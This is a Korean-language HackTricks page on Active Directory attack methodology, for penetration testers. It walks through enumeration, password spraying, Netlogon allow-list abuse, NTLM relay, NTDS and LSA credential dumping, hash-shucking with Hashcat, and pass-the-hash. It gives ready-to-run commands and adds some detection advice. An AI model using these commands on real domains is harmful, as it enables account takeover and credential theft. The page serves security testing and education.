# <span class="translation-source-anchor" id="active-directory-methodology"></span>Active Directory 방법론

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>기본 개요

**Active Directory**는 네트워크의 **도메인**, **사용자**, **개체**를 효율적으로 생성하고 관리할 수 있도록 **네트워크 관리자**를 지원하는 핵심 기술입니다. 확장성을 고려해 설계되어 있어 많은 사용자를 관리하기 쉬운 **그룹**과 **하위 그룹**으로 구성하고, 다양한 수준에서 **액세스 권한**을 제어할 수 있습니다.

**Active Directory** 구조는 세 가지 주요 계층인 **도메인**, **트리**, **포리스트**로 구성됩니다. **도메인**은 공통 데이터베이스를 공유하는 **사용자**나 **장치**와 같은 개체의 모음입니다. **트리**는 공통 구조로 연결된 이러한 도메인들의 그룹이며, **포리스트**는 여러 트리의 모음으로, **트러스트 관계**를 통해 서로 연결되어 조직 구조의 최상위 계층을 이룹니다. 각 계층에서 특정 **액세스** 및 **통신 권한**을 지정할 수 있습니다.

**Active Directory**의 주요 개념은 다음과 같습니다.

1. **디렉터리** – Active Directory 개체와 관련된 모든 정보를 저장합니다.
2. **개체** – **사용자**, **그룹**, **공유 폴더** 등 디렉터리 내의 엔터티를 가리킵니다.
3. **도메인** – 디렉터리 개체를 담는 컨테이너입니다. 하나의 **포리스트**에 여러 도메인이 함께 존재할 수 있으며, 각 도메인은 자체 개체 모음을 유지합니다.
4. **트리** – 공통 루트 도메인을 공유하는 도메인들의 그룹입니다.
5. **포리스트** – 여러 트리로 구성되며 트리 간에 **트러스트 관계**를 맺는, Active Directory 조직 구조의 최상위 계층입니다.

**Active Directory 도메인 서비스(AD DS)** 는 네트워크 내 중앙 집중식 관리와 통신에 필수적인 다양한 서비스를 제공합니다. 이러한 서비스는 다음과 같습니다.

1. **도메인 서비스** – 데이터를 중앙 집중식으로 저장하고 **사용자**와 **도메인** 간의 상호 작용을 관리하며, **인증** 및 **검색** 기능을 제공합니다.
2. **인증서 서비스** – 보안 **디지털 인증서**의 생성, 배포 및 관리를 담당합니다.
3. **경량 디렉터리 서비스** – **LDAP 프로토콜**을 통해 디렉터리를 사용하는 애플리케이션을 지원합니다.
4. **디렉터리 페더레이션 서비스** – 한 번의 세션으로 여러 웹 애플리케이션에서 사용자를 인증할 수 있는 **싱글 사인온** 기능을 제공합니다.
5. **권한 관리** – 저작권이 있는 자료의 무단 배포와 사용을 규제하여 이를 보호합니다.
6. **DNS 서비스** – **도메인 이름**을 확인하는 데 필수적입니다.

자세한 설명은 다음을 확인하세요: [**TechTerms - Active Directory 정의**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Kerberos 인증**

**AD를 공격**하는 방법을 배우려면 **Kerberos 인증 프로세스**를 제대로 **이해해야** 합니다.\
[**작동 방식을 아직 모르겠다면 이 페이지를 읽어 보세요.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>치트 시트

어떤 명령을 실행해 AD를 열거하거나 익스플로잇할 수 있는지 빠르게 확인하려면 [https://wadcoms.github.io/](https://wadcoms.github.io)에서 많은 내용을 참고할 수 있습니다.

> [!WARNING]
> Kerberos 통신은 일반적으로 클라이언트가 올바른 SPN의 티켓을 얻을 수 있도록 **정규화된 도메인 이름(FQDN)이 필요합니다.** IP 주소로 머신에 접속하면 Kerberos 대신 NTLM으로 대체되는 경우가 많습니다.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Active Directory 정찰(자격 증명/세션 없음)

AD 환경에 접근할 수 있지만 자격 증명/세션이 없다면 다음을 수행할 수 있습니다.

- **네트워크 침투 테스트:**
  - 네트워크를 스캔하고 머신과 열린 포트를 찾아 **취약점을 익스플로잇**하거나 해당 머신에서 **자격 증명을 추출**해 보세요(예: [프린터는 매우 흥미로운 표적이 될 수 있습니다](ad-information-in-printers.md)).
  - DNS를 열거하면 도메인의 웹 서버, 프린터, 공유 폴더, VPN, 미디어 서버 등 주요 서버에 관한 정보를 얻을 수 있습니다.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - 자세한 방법은 일반 [**침투 테스트 방법론**](../../generic-methodologies-and-resources/pentesting-methodology.md)을 참고하세요.
- **SMB 서비스에서 null 및 Guest 접근을 확인하세요** (최신 Windows 버전에서는 작동하지 않습니다).:
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - SMB 서버 열거 방법에 대한 자세한 가이드는 여기에서 확인할 수 있습니다.


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **LDAP 열거**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - LDAP 열거 방법에 대한 자세한 가이드는 여기에서 확인할 수 있습니다(**익명 액세스에 특히 주의하세요**).:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **네트워크 포이즈닝**
  - Responder로 서비스를 가장해 [**자격 증명을 수집하세요**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - [**릴레이 공격을 악용해**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) 호스트에 접근하세요
  - [**evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)로 가짜 UPnP 서비스를 **노출해** 자격 증명을 수집하세요.
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - 내부 문서, 소셜 미디어, 도메인 환경 내 서비스(주로 웹), 그리고 공개적으로 이용 가능한 정보에서 사용자 이름/이름을 추출하세요.
  - 회사 직원의 전체 이름을 알아냈다면, 여러 AD **사용자 이름 규칙(**[**여기에서 확인**](https://activedirectorypro.com/active-directory-user-naming-convention/))을 시도해 볼 수 있습니다. 가장 흔한 규칙은 _이름성_, _이름.성_, _이름성_ (각각 3글자), _이름.성_, _이름성_, _이름.성_, _성 이름_, _성.이름_, _성이름_, _성.이름 첫 글자_, _무작위 영문자 3개와 무작위 숫자 3개_ (abc123)입니다.
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>사용자 열거

- **익명 SMB/LDAP 열거:** [**SMB 침투 테스트**](../../network-services-pentesting/pentesting-smb/index.html) 및 [**LDAP 침투 테스트**](../../network-services-pentesting/pentesting-ldap.md) 페이지를 확인하세요.
- **Kerbrute 열거**: **유효하지 않은 사용자 이름을 요청하면** 서버는 **Kerberos 오류** 코드 _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_ 를 반환하므로 사용자 이름이 유효하지 않다는 것을 확인할 수 있습니다. **유효한 사용자 이름**의 경우 **AS-REP 응답의 TGT**가 반환되거나 _KRB5KDC_ERR_PREAUTH_REQUIRED_ 오류가 반환됩니다. 이는 사용자에게 사전 인증이 필요하다는 뜻입니다.
- **MS-NRPC에 대한 인증 없음**: 도메인 컨트롤러의 MS-NRPC(Netlogon) 인터페이스에 auth-level = 1(인증 없음)을 사용합니다. 이 방법은 MS-NRPC 인터페이스에 바인딩한 후 `DsrGetDcNameEx2` 함수를 호출해 자격 증명 없이 사용자 또는 컴퓨터가 존재하는지 확인합니다. [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) 도구는 이러한 유형의 열거를 구현합니다. 연구 내용은 [여기](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)에서 확인할 수 있습니다<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **OWA(Outlook Web Access) 서버**

네트워크에서 이러한 서버를 발견했다면 서버를 대상으로 **사용자 열거**도 수행할 수 있습니다. 예를 들어 [**MailSniper**](https://github.com/dafthack/MailSniper) 도구를 사용할 수 있습니다:

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> 사용자 이름 목록은 [**이 GitHub 저장소**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names)와 다른 저장소([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames))에서 찾을 수 있습니다.
>
> 하지만 이 단계에 앞서 수행했어야 하는 정찰 과정에서 **회사에서 근무하는 사람들의 이름**을 알아두어야 합니다. 이름과 성을 사용해 [**namemash.py**](https://gist.github.com/superkojiman/11076951) 스크립트로 유효할 가능성이 있는 사용자 이름을 생성할 수 있습니다.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Netlogon 취약 채널 허용 목록 악용(Onelogon)

DC에 **Zerologon** 패치가 적용된 후에도 명시적으로 허용 목록에 추가된 계정은 **레거시/취약한 Netlogon 보안 채널 동작**에 여전히 노출될 수 있습니다. 위험한 구성은 GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** 또는 이에 대응하는 레지스트리 값 **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`** 입니다.

이 값은 **SDDL 보안 설명자**입니다([보안 설명자](security-descriptors.md) 참고). DACL에서 관련 ACE가 부여된 계정이나 그룹은 공격 대상이 될 수 있습니다. 예를 들어 `O:BAG:BAD:(A;;RC;;;WD)`는 사실상 **Everyone**을 허용 목록에 추가합니다.

실제 작업 절차:

1. **허용 목록에 포함된 보안 주체를 식별합니다** . **SYSVOL/GPO**와 **실행 중인 DC의 레지스트리**를 모두 확인합니다.
2. SDDL에서 찾은 **SID를 확인해** 실제 AD 사용자/컴퓨터에 대응시키고, **DC 컴퓨터 계정**, **트러스트 계정** 및 기타 권한이 높은 컴퓨터를 우선순위에 둡니다.
3. 허용 목록에 포함된 계정으로 **MS-NRPC/Netlogon 인증**을 반복해서 시도합니다.
4. 추측이 성공하면 **Netlogon 암호 설정**을 악용해 대상 계정의 암호를 재설정합니다(공개 PoC에서는 빈 문자열로 설정합니다).<sup>[[9]](#references)[[10]](#references)</sup>

공개된 아티팩트에서 발췌한 빠른 분류/실습 예시:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- **스캐너**가 유용한 이유는 실제 허용 목록이 **SYSVOL**, **레지스트리** 또는 양쪽 모두에 존재할 수 있기 때문입니다.
- 취약한 계정을 식별한 후에는 익스플로잇 경로 자체가 **도메인 관리자 권한을 요구하지 않는다**는 점이 중요합니다.
- `DC$`와 같은 **도메인 컨트롤러 컴퓨터 계정**을 침해하면 해당 암호를 재설정해 더 광범위한 **AD 장악** 경로를 직접 열 수 있으므로 특히 위험합니다.
- **무차별 대입 공격의 실현 가능성**은 모드에 따라 다릅니다. 공개된 자료에는 중간자 공격 방식, 다른 컴퓨터 계정을 사용할 수 있을 때의 **24비트** 무차별 대입 공격, 그리고 더 느린 **32비트** 변형이 설명되어 있습니다.

탐지 및 보안 강화 참고 사항:

- 허용 목록 정책을 감사하고, 일시적이며 명시적으로 필요한 호환성 예외를 제외한 항목은 모두 제거하세요.
- DC의 **System** 이벤트 **5827/5828/5829/5830/5831**을 모니터링하여 취약한 Netlogon 연결이 거부되거나, 발견되거나, 정책에 따라 명시적으로 허용되는지 확인하세요.
- `VulnerableChannelAllowList`의 계정은 레거시 종속성을 제거할 때까지 **고위험**으로 취급하세요.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>사용자 이름을 하나 이상 알고 있는 경우

좋습니다. 유효한 사용자 이름은 이미 알고 있지만 암호는 모르는 상황이군요... 그렇다면 다음을 시도해 보세요:

- [**ASREPRoast**](asreproast.md): 사용자에게 _DONT_REQ_PREAUTH_ 특성이 **없으면** , 해당 사용자의 암호에서 파생된 값으로 암호화된 데이터가 포함된 **AS_REP 메시지를 요청**할 수 있습니다.
- [**암호 스프레이**](password-spraying.md): 발견한 사용자마다 가장 **흔한 암호**를 시도해 보세요. 누군가 취약한 암호를 사용하고 있을 수도 있습니다(암호 정책!을 염두에 두세요).
  - 사용자 메일 서버에 접근할 수 있는지 확인하기 위해 **OWA 서버에 암호 스프레이 공격을 시도**할 수도 있습니다.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>LLMNR/NBT-NS 포이즈닝

**네트워크**의 일부 프로토콜을 **포이즈닝**해 크래킹할 **해시** 챌린지를 **얻을** 수 있습니다:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM 릴레이

Active Directory 열거를 통해 사용자 이름, 이메일 식별자와 명명 패턴, 대상 후보 호스트, 그리고 인증을 유도할 수 있는 서비스를 파악할 수 있습니다. 이 정보를 바탕으로 실행 가능한 NTLM [**릴레이 공격**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)과 AD 환경으로 진입할 수 있는 잠재적 경로를 식별하세요.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>NetExec 워크스페이스 기반 정찰 및 릴레이 상태 점검

- **`nxcdb` 워크스페이스**를 사용해 참여 건별로 AD 정찰 상태를 관리하세요. `workspace create <name>`를 실행하면 프로토콜별 SQLite 데이터베이스가 `~/.nxc/workspaces/<name>` 아래에 생성됩니다(smb/mssql/winrm/ldap 등). `proto smb|mssql|winrm`으로 보기를 전환하고 `creds`로 수집한 비밀 정보를 나열하세요. 작업이 끝나면 민감한 데이터를 직접 삭제하세요: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- **`netexec smb <cidr>`** 를 사용해 서브넷을 빠르게 탐색하면 **도메인**, **OS 빌드**, **SMB 서명 요구 사항**, **Null Auth**를 확인할 수 있습니다. `(signing:False)`로 표시된 구성원은 **릴레이 공격에 취약**하며, DC는 대개 서명을 요구합니다.
- NetExec 출력에서 바로 **/etc/hosts의 호스트 이름**을 생성해 타깃 지정 작업을 간소화하세요:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- 서명 때문에 **DC로의 SMB 릴레이가 차단된 경우에도** **LDAP** 보안 상태를 확인하세요: `netexec ldap <dc>`는 `(signing:None)` / 취약한 채널 바인딩을 나타냅니다. SMB 서명은 필수지만 LDAP 서명은 비활성화된 DC는 **LDAP 릴레이** 공격에 여전히 취약한 대상이며, **SPN 없는 RBCD**와 같은 공격에 악용될 수 있습니다.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>클라이언트 측 프린터 자격 증명 유출 → 도메인 자격 증명 일괄 검증

- 프린터/웹 UI에 **마스킹된 관리자 비밀번호가 HTML에 삽입되어** 있는 경우가 있습니다. 소스 보기/개발자 도구를 이용하면 평문을 확인할 수 있고(예: `<input value="<password>">`), Basic 인증으로 스캔/인쇄 저장소에 접근할 수 있습니다.
- 가져온 인쇄 작업물에 사용자별 비밀번호가 포함된 **평문 온보딩 문서**가 있을 수 있습니다. 테스트할 때는 짝을 맞춰 두세요:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>NTLM 자격 증명 탈취

**다른 PC나 공유에 접근**할 수 있는 **널 또는 게스트 사용자** 권한이 있다면, (SCF 파일 같은) 파일을 **배치할** 수 있습니다. 누군가 해당 파일에 접근하면 **사용자를 상대로 NTLM 인증을 유도할** 수 있으므로 NTLM **챌린지**를 **탈취**해 크래킹할 수 있습니다:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>해시 셔킹 및 NT 후보 공격

**해시 셔킹**은 이미 보유한 모든 NT 해시를, 키 재료가 NT 해시에서 직접 파생되는 다른 느린 형식의 후보 비밀번호로 취급합니다. Kerberos RC4 티켓, NetNTLM 챌린지 또는 캐시된 자격 증명에 대해 긴 암호 구문을 무차별 대입하는 대신, NT 해시를 Hashcat의 NT 후보 모드에 입력해 평문을 알아내지 않고도 비밀번호 재사용 여부를 검증할 수 있습니다. 이는 수천 개의 현재 및 과거 NT 해시를 수집할 수 있는 도메인 침해 이후 특히 효과적입니다.<sup>[[5]](#references)</sup>

다음과 같은 경우 셔킹을 사용하세요:

- DCSync, SAM/SECURITY 덤프 또는 자격 증명 보관소에서 확보한 NT 해시 모음이 있고, 다른 도메인/포리스트에서 재사용되는지 확인해야 하는 경우.
- RC4 기반 Kerberos 자료(`$krb5tgs$23$`, `$krb5asrep$23$`), NetNTLM 응답 또는 DCC/DCC2 블롭을 캡처한 경우.
- 크래킹할 수 없을 만큼 긴 암호 구문의 재사용을 빠르게 입증한 뒤 Pass-the-Hash로 즉시 피벗하려는 경우.

이 기법은 키가 NT 해시가 아닌 암호화 유형(예: Kerberos etype 17/18 AES)에는 **작동하지 않습니다** . 도메인에서 AES만 허용한다면 일반 비밀번호 모드로 되돌아가야 합니다.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>NT 해시 모음 구축

- **DCSync/NTDS** – `secretsdump.py`에서 히스토리 옵션을 사용해 가능한 한 많은 NT 해시(및 이전 값)를 가져옵니다:

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  히스토리 항목은 후보군을 크게 넓혀 줍니다. Microsoft는 계정당 이전 해시를 최대 24개까지 저장할 수 있습니다. NTDS 비밀 정보를 수집하는 다른 방법은 다음을 참조하세요:

{{#ref}}
dcsync.md
{{#endref}}

- **엔드포인트 캐시 덤프** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (또는 Mimikatz `lsadump::sam /patch`)는 로컬 SAM/SECURITY 데이터와 캐시된 도메인 로그온 정보(DCC/DCC2)를 추출합니다. 중복을 제거한 뒤 해당 해시를 같은 `nt_candidates.txt` 목록에 추가하세요.
- **메타데이터 추적** – 각 해시를 생성한 사용자 이름/도메인을 기록해 두세요(단어 목록에 16진수 값만 있더라도). 해시가 일치하면 Hashcat이 일치 후보를 출력하는 즉시 어떤 보안 주체가 비밀번호를 재사용하는지 알 수 있습니다.
- 셔킹 시 일치할 가능성을 극대화하려면 같은 포리스트 또는 신뢰 관계가 설정된 포리스트의 후보를 우선적으로 사용하세요.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Hashcat NT 후보 모드

| 해시 유형                                | 암호 모드 | NT 후보 모드 |
| ---------------------------------------- | ------------- | ----------------- |
| 도메인 캐시 자격 증명(DCC)          | 1100          | 31500             |
| 도메인 캐시 자격 증명 2(DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Kerberos 5 etype 23 AS-REQ 사전 인증      | 7500          | _N/A_             |
| Kerberos 5 etype 23 TGS-REP(Kerberoast) | 13100         | 35300             |
| Kerberos 5 암호화 유형 23 AS-REP               | 18200         | 35400             |

Notes:

- NT 후보 입력은 **원시 32자리 16진수 NT 해시여야 합니다**. 키 후보 데이터가 변형되어 손상되지 않도록 규칙 엔진을 비활성화하세요(`-r` 사용 금지, 하이브리드 모드 사용 금지).
- 이 모드가 본질적으로 더 빠른 것은 아니지만, NTLM 키 공간(~30,000 MH/s, M3 Max 기준)은 Kerberos RC4(~300 MH/s)보다 약 100배 빠릅니다. 엄선한 NT 목록을 테스트하는 것이 느린 형식으로 전체 암호 공간을 탐색하는 것보다 훨씬 저렴합니다.
- 최근에 출시된 모드 31500/31600/35300/35400을 사용하려면 항상 **최신 Hashcat 빌드**를 사용하세요(`git clone https://github.com/hashcat/hashcat && make install`).<sup>[[7]](#references)</sup>
- 현재 AS-REQ 사전 인증용 NT 모드는 없으며, AES 이타입(19600/19700)은 원시 NT 해시가 아니라 UTF-16LE 암호에서 PBKDF2를 통해 키를 파생하므로 평문 암호가 필요합니다.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>예시 – Kerberoast RC4(모드 35300)

1. 권한이 낮은 사용자로 대상 SPN의 RC4 TGS를 캡처합니다(자세한 내용은 Kerberoast 페이지 참조):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. NT 목록으로 티켓을 해독합니다:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat은 각 NT 후보에서 RC4 키를 파생하고 `$krb5tgs$23$...` 블롭을 검증합니다. 일치 항목이 있으면 서비스 계정이 기존 NT 해시 중 하나를 사용한다는 뜻입니다.

3. 즉시 PtH로 전환합니다:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   필요한 경우 나중에 `hashcat -m 1000 <matched_hash> wordlists/`를 사용해 평문을 복구할 수도 있습니다.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>예시 – 캐시된 자격 증명(모드 31600)

1. 침해된 워크스테이션에서 캐시된 로그온 정보를 덤프합니다:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. 관심 있는 도메인 사용자의 DCC2 행을 `dcc2_highpriv.txt`에 복사한 뒤 해독합니다:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. 일치하면 목록에 이미 알려진 NT 해시가 확인되어, 캐시된 사용자가 같은 암호를 재사용하고 있음을 증명합니다. 이를 PtH에 바로 사용하거나(`nxc smb <dc_ip> -u highpriv -H <hash>`), 빠른 NTLM 모드에서 무차별 대입해 원래 문자열을 알아낼 수 있습니다.

NetNTLM 챌린지-응답(`-m 27000/27100`)과 DCC(`-m 31500`)에도 정확히 같은 작업 흐름을 적용할 수 있습니다. 일치 항목을 찾으면 릴레이, SMB/WMI/WinRM PtH를 실행하거나 오프라인에서 마스크/규칙을 사용해 NT 해시를 다시 크래킹할 수 있습니다.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>자격 증명/세션을 이용한 Active Directory 열거

이 단계에서는 **유효한 도메인 계정의 자격 증명이나 세션을 이미 탈취한 상태여야 합니다.** 유효한 자격 증명이 있거나 도메인 사용자 권한의 셸을 확보했다면, **앞서 제시한 방법으로도 다른 사용자의 계정을 탈취할 수 있다는 점을 기억해야 합니다**.

인증된 열거를 시작하기 전에 **Kerberos 더블 홉 문제**를 이해하세요.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>열거

계정을 탈취하는 것은 **도메인 평가를 위한 중요한 단계**입니다. 이를 통해 인증된 **Active Directory 열거**가 가능해집니다:

[**ASREPRoast**](asreproast.md)의 경우, 이제 취약할 가능성이 있는 모든 사용자를 찾을 수 있고, [**Password Spraying**](password-spraying.md)의 경우 모든 사용자 이름의 **목록**을 확보한 다음 탈취한 계정의 암호, 빈 암호, 새로 알아낸 유력한 암호를 시도할 수 있습니다.

- 기본적인 정찰에는 [**CMD를 사용할 수 있습니다**](../basic-cmd-for-pentesters.md#domain-info).
- 정찰에 [**PowerShell을 사용할 수도 있습니다**](../basic-powershell-for-pentesters/index.html). 이 방법은 더 은밀합니다.
- 더 자세한 정보를 얻으려면 [**PowerView를 사용할 수도 있습니다**](../basic-powershell-for-pentesters/powerview.md).
- Active Directory 정찰에 사용할 수 있는 또 다른 훌륭한 도구는 [**BloodHound**](bloodhound.md)입니다. (사용하는 수집 방법에 따라 다르지만) **그다지 은밀하지는 않습니다** . 하지만 **은밀성에 신경 쓰지 않는다면** 꼭 사용해 보세요. 어떤 사용자가 RDP를 사용할 수 있는지, 다른 그룹으로 이어지는 경로가 무엇인지 등을 확인할 수 있습니다.
  - **기타 자동화된 AD 열거 도구:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- 흥미로운 정보가 들어 있을 수 있는 [**AD의 DNS 레코드**](ad-dns-records.md).
- 디렉터리를 열거할 때 사용할 수 있는 **GUI 도구**로는 **SysInternal** Suite의 **AdExplorer.exe**가 있습니다.
- **ldapsearch**를 사용해 LDAP 데이터베이스에서 검색하여 _userPassword_ 및 _unixUserPassword_ 필드뿐만 아니라 사용자의 _description_ 및 _info_ 메모에서도 자격 증명을 찾아볼 수 있습니다. _info_ 에 있는 암호처럼 보이는 레이블 없는 문자열은 후보일 뿐입니다. 용도와 유효성을 별도로 확인하고, 일반적인 열거 출력에 메모 내용을 포함하지 마세요. 다른 방법은 PayloadsAllTheThings의 [AD 사용자 설명란의 암호](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment)를 참조하세요.
- 권한이 허용되는 경우 `\\<dc>\NETLOGON` 또는 `\\<dc>\SYSVOL\<domain>\scripts` 아래에 있는 **접근 가능한** 도메인 로그온 및 드라이브 매핑 스크립트를 검토하세요. NETLOGON 공유의 스크립트 디렉터리 역할은 [Microsoft 문서](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller)에 설명되어 있습니다. 먼저 이름을 나열한 다음, 크기 제한을 두고 관련성이 있으며 읽을 수 있는 스크립트만 살펴보세요. 일반적인 열거 과정에서 공유의 전체 내용을 덤프하거나 자격 증명 값을 출력하지 마세요. PowerShell에서 [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring)를 호출해도 스크립트에 저장된 암호 리터럴은 **보호되지 않습니다** . 호출만으로 비밀 정보가 하드코딩되어 있다고 입증되는 것은 아닙니다. 실제 입력을 추적한 다음 계정, 자격 증명의 유효성, 권한을 각각 확인하세요. 도메인 스크립트는 원격 공유 검토를 위한 것으로, 로컬 호스트 열거와는 별개입니다.
- **Linux**를 사용한다면 [**pywerview**](https://github.com/the-useless-one/pywerview)로 도메인을 열거할 수도 있습니다.
- 다음과 같은 자동화 도구를 사용해 볼 수도 있습니다.
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **모든 도메인 사용자 추출**

  Windows에서는 도메인의 모든 사용자 이름을 매우 쉽게 가져올 수 있습니다(`net user /domain` ,`Get-DomainUser` 또는 `wmic useraccount get name,sid`). Linux에서는 다음을 사용할 수 있습니다. `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` 또는 `enum4linux -a -u "user" -p "password" <DC IP>`

> 열거 섹션이 짧아 보이더라도 전체 과정에서 가장 중요한 부분입니다. 링크(특히 cmd, powershell, powerview, BloodHound 링크)를 확인하고, 도메인 열거 방법을 익힌 뒤 익숙해질 때까지 연습하세요. 평가 중에는 이 단계가 DA로 가는 방법을 찾거나, 아무것도 할 수 없다고 판단하는 중요한 순간이 됩니다.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>예측 가능한 사전 생성 컴퓨터 계정 -> gMSA 암호 접근

